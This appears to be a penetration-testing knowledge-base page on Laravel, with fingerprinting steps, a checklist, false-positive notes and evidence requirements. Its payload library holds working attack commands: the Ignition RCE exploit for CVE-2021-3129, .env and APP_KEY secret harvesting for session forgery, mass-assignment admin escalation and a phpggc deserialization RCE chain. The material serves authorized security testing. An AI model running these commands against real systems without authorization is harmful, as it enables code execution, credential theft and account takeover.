# Laravel — tech-stack vuln knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Fingerprinting

**Strong indicators:**
- `/.env` returns `APP_KEY=base64:...` and `DB_PASSWORD` (Laravel's distinct env format)
- `/storage/logs/laravel.log` returns a Laravel stack trace
- `/_ignition/health-check` returns JSON (Ignition debug tool health endpoint)
- `/telescope/requests` contains the string `Laravel Telescope`
- Debug page shows `Whoops! There was an error.` + `Ignition` or an `Illuminate`-namespaced stack trace

**Weak/noisy alone:** generic `/api`, bare `composer.json` (shared by many PHP frameworks incl. Symfony), bare `/storage/`, `.env.example` (frequently committed as a template, not a leak).

## Testing Checklist

1. Fingerprint via `/.env` and `/composer.json`.
2. Confirm via `/_ignition/health-check` and `/storage/logs/laravel.log` (expect 404 if hardened; investigate the full RCE chain below if not).
3. Determine version via `composer.json`/`composer.lock` (`laravel/framework` constraint) or the debug-page footer (`Laravel v9.52.15 (PHP v8.1)`).
4. Check `/telescope` and `/horizon` — should both require auth; anonymous 200 is Critical on its own (full request/DB-query/Redis-command logs, or queue job payloads with embedded secrets).
5. Test every signed URL (`?signature=...` query param) for parameter-tampering and signature-stripping.
6. Re-send every mass-assignment-sensitive write endpoint (profile update, registration) with extra speculative fields (`is_admin`, `role`, `admin`, `verified`).
7. Check for the `?--env=` CLI-arg-via-querystring override (CVE-2024-52301) if `register_argc_argv` might be on.

## Technique / Payload Library

**Phase 1 — Fingerprint:**
```bash
curl -sI https://$TARGET/ | grep -i "laravel_session\|x-powered-by.*php"
curl -s https://$TARGET/ | grep -i "laravel\|Illuminate\|csrf-token"
for path in /storage /public /resources "/vendor/laravel" "/.env" "/artisan"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" != "404" ] && echo "$path: $STATUS"
done
curl -s "https://$TARGET/definitely-does-not-exist-xyz" | grep -i "laravel\|Whoops\|Ignition\|symfony"
```

**Phase 2 — Debug mode & Ignition RCE (CVE-2021-3129, Laravel < 8.4.2 + `APP_DEBUG=true`):**
```bash
curl -s "https://$TARGET/nonexistent" | grep -i "Whoops\|APP_DEBUG\|Ignition"
curl -s "https://$TARGET/_ignition/health-check" | head -5
# Tool: ambionics/laravel-ignition-rce
git clone https://github.com/ambionics/laravel-ignition-rce /tmp/laravel-rce
php /tmp/laravel-rce/exploit.php https://$TARGET "id"
# Manual solution-request RCE primitive:
curl -s -X POST "https://$TARGET/_ignition/execute-solution" \
  -H "Content-Type: application/json" \
  -d '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"variableName":"x","viewFile":"php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"}}'
```

**Phase 3 — Telescope & Horizon exposure:**
```bash
curl -s "https://$TARGET/telescope/api/requests" | python3 -m json.tool 2>/dev/null | head -50
curl -s "https://$TARGET/telescope/api/environment" | python3 -m json.tool 2>/dev/null | head -50
curl -s "https://$TARGET/horizon/api/jobs/failed" | python3 -m json.tool 2>/dev/null | head -50
# Failed-job payloads frequently embed full prior request data including auth tokens.
```

**Phase 4 — `.env` / `APP_KEY` exposure → session forgery → ATO:**
```bash
curl -s "https://$TARGET/.env" | grep -i "APP_KEY\|DB_PASSWORD\|SECRET\|KEY"
curl -s "https://$TARGET/.env.production"; curl -s "https://$TARGET/.env.backup"; curl -s "https://$TARGET/.env.local"
# APP_KEY leaked -> decrypt all Laravel-encrypted cookies -> forge any user's session cookie.
```

**Phase 4b — Env override via query args (CVE-2024-52301)**, when `register_argc_argv=On`:
```bash
curl -s "https://$TARGET/?--env=local"
curl -s "https://$TARGET/login?--env=testing"
# Fixed 11.31.0 / 10.48.23 / 9.52.17.
```

**Phase 5 — Signed URL manipulation:**
```bash
SIGNED_URL="https://$TARGET/unsubscribe?user=123&email=test@test.com&signature=VALID_SIG"
curl -s "${SIGNED_URL/user=123/user=999}"       # should fail if properly signed
curl -s "${SIGNED_URL/&signature=VALID_SIG/}"   # strip signature entirely
curl -s "${SIGNED_URL}&extra=malicious"         # does it validate ALL params, or just some?
```

**Phase 6 — Mass assignment via Eloquent** (`$guarded=[]` / `$fillable` misuse):
```bash
curl -s -X POST "https://$TARGET/api/profile" -H "Cookie: laravel_session=SESSION" \
  -H "Content-Type: application/json" \
  -d '{"name":"Test","email":"test@test.com","is_admin":true,"role":"admin"}'
curl -s -X POST "https://$TARGET/api/register" -H "Content-Type: application/json" \
  -d '{"name":"Test","email":"test@new.com","password":"test123","verified":true,"admin":1}'
```

**Phase 7 — Cookie deserialization (phpggc gadget chains)**, if `APP_KEY` is known:
```bash
php phpggc Laravel/RCE5 system 'id' | base64
# sign with APP_KEY via a laravel-cookie-forge helper, then submit as the session cookie
```

## Known CVEs (high-signal sample)

- **CVE-2021-3129** (Ignition < 2.5.2, bundled with Laravel) — unauthenticated RCE via `/_ignition/execute-solution` log-poisoning. CVSS 9.8 CRITICAL.
- **CVE-2024-52301** — `register_argc_argv` + query-string parsed as CLI args → `?--env=` overrides `APP_ENV` over HTTP, flipping the app into weaker `local`/`testing` config. Fixed 11.31.0 / 10.48.23 / 9.52.17.

## Known False-Positive Patterns

- `/.env.example` is a template, not `/.env` — contains placeholders, not real secrets.
- `/telescope` 404 may just mean a different app reused the same path string — confirm the literal `Telescope` marker before concluding exposure.
- `composer.json` string `laravel/framework` must actually be present — many PHP projects (incl. Symfony) ship a `composer.json` that is NOT Laravel's.
- A reverse proxy may return 200 for `/.env` with an empty body or a redirect page — verify the `APP_KEY=` marker is literally present in the body, not just a 200 status.
- `storage/logs/laravel.log` may exist but be empty (rotated) — check `Content-Length` before treating as a finding.

## Evidence Requirements

- Ignition RCE: command output (e.g. `id`) returned in the response, or OOB callback.
- Telescope/Horizon: API response containing real DB queries/credentials/tokens, not just a reachable login page.
- `.env`/APP_KEY: forged session cookie accepted by the server AND returns a different (victim) user's data — not just successful decoding of the key.
- Mass assignment: the extra field (`is_admin`, etc.) is confirmed persisted server-side (re-fetch the profile/account and see the elevated value), not just accepted in the request body.

## Related Writeups

- No dedicated Laravel writeup found in `writeups/processed/` as of 2026-11-09.

## Sources

- skills2: `hunt-laravel/SKILL.md`, `enriched-security-skills/laravel/SKILL.md`
- `cve-knowledge/references/CVE-2021-3129.md`
- `hackerone-knowledge/references/report-taxonomy.md`

Cross-refs: `memory/targets/account-takeover.md` (APP_KEY → session forgery chain), `memory/targets/mass-assignment.md`, `memory/targets/rce.md`.
